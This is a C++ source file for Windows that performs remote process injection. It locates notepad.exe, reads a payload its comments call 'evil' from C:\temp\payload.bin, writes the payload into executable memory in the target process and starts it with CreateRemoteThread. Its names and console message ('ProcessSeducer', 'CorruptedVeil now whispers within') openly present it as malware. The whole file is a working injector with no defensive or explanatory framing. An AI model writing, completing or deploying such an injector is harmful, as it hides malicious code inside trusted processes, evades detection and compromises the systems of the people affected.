#include <iostream>
#include <windows.h>
#include <TlHelp32.h>

#define PAYLOAD_PATH "C:\\temp\\payload.bin"

// The VesselLocator will find the process ID of a target process
DWORD VesselLocator(const wchar_t* processName) {
    PROCESSENTRY32 pe32;
    pe32.dwSize = sizeof(PROCESSENTRY32);
    HANDLE hProcessSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);

    if (hProcessSnap == INVALID_HANDLE_VALUE) {
        return 0;
    }

    if (!Process32First(hProcessSnap, &pe32)) {
        CloseHandle(hProcessSnap);
        return 0;
    }

    do {
        if (lstrcmpiW(pe32.szExeFile, processName) == 0) {
            CloseHandle(hProcessSnap);
            return pe32.th32ProcessID;
        }
    } while (Process32Next(hProcessSnap, &pe32));

    CloseHandle(hProcessSnap);
    return 0;
}

// The ProcessSeducer class will manage the entire injection process
class ProcessSeducer {
public:
    int PerformSeduction() {
        // The vessel we shall possess
        const wchar_t* targetProcess = L"notepad.exe";
        DWORD pid = VesselLocator(targetProcess);

        if (pid == 0) {
            std::cerr << "Failed to find the target process. It must be running first." << std::endl;
            return 1;
        }

        // Let's get a handle to the target process with all the necessary access rights
        HANDLE hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
        if (hProcess == NULL) {
            std::cerr << "Could not open handle to the process." << std::endl;
            return 1;
        }

        // Read our evil payload into memory
        HANDLE hFile = CreateFileA(PAYLOAD_PATH, GENERIC_READ, 0, NULL, OPEN_EXISTING, 0, NULL);
        if (hFile == INVALID_HANDLE_VALUE) {
            std::cerr << "Could not open payload file." << std::endl;
            CloseHandle(hProcess);
            return 1;
        }

        DWORD payloadSize = GetFileSize(hFile, NULL);
        LPVOID payload = VirtualAlloc(NULL, payloadSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (payload == NULL) {
            std::cerr << "Could not allocate memory for payload." << std::endl;
            CloseHandle(hFile);
            CloseHandle(hProcess);
            return 1;
        }

        DWORD bytesRead;
        ReadFile(hFile, payload, payloadSize, &bytesRead, NULL);
        CloseHandle(hFile);

        // Allocate memory in the target process's virtual address space
        LPVOID remote_memory = VirtualAllocEx(hProcess, NULL, payloadSize, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
        if (remote_memory == NULL) {
            std::cerr << "Could not allocate memory in target process." << std::endl;
            VirtualFree(payload, 0, MEM_RELEASE);
            CloseHandle(hProcess);
            return 1;
        }

        // Write our payload into the newly allocated memory
        if (!WriteProcessMemory(hProcess, remote_memory, payload, payloadSize, NULL)) {
            std::cerr << "Could not write to the target process's memory." << std::endl;
            VirtualFreeEx(hProcess, remote_memory, 0, MEM_RELEASE);
            VirtualFree(payload, 0, MEM_RELEASE);
            CloseHandle(hProcess);
            return 1;
        }

        // Create a new thread to execute our payload
        HANDLE hThread = CreateRemoteThread(hProcess, NULL, 0, (LPTHREAD_START_ROUTINE)remote_memory, NULL, 0, NULL);
        if (hThread == NULL) {
            std::cerr << "Could not create remote thread." << std::endl;
            VirtualFreeEx(hProcess, remote_memory, 0, MEM_RELEASE);
            VirtualFree(payload, 0, MEM_RELEASE);
            CloseHandle(hProcess);
            return 1;
        }

        std::cout << "The CorruptedVeil now whispers within the heart of " << targetProcess << "." << std::endl;

        WaitForSingleObject(hThread, INFINITE);

        CloseHandle(hThread);
        CloseHandle(hProcess);
        VirtualFree(payload, 0, MEM_RELEASE);
        return 0;
    }
};

int main() {
    ProcessSeducer injector;
    return injector.PerformSeduction();
}
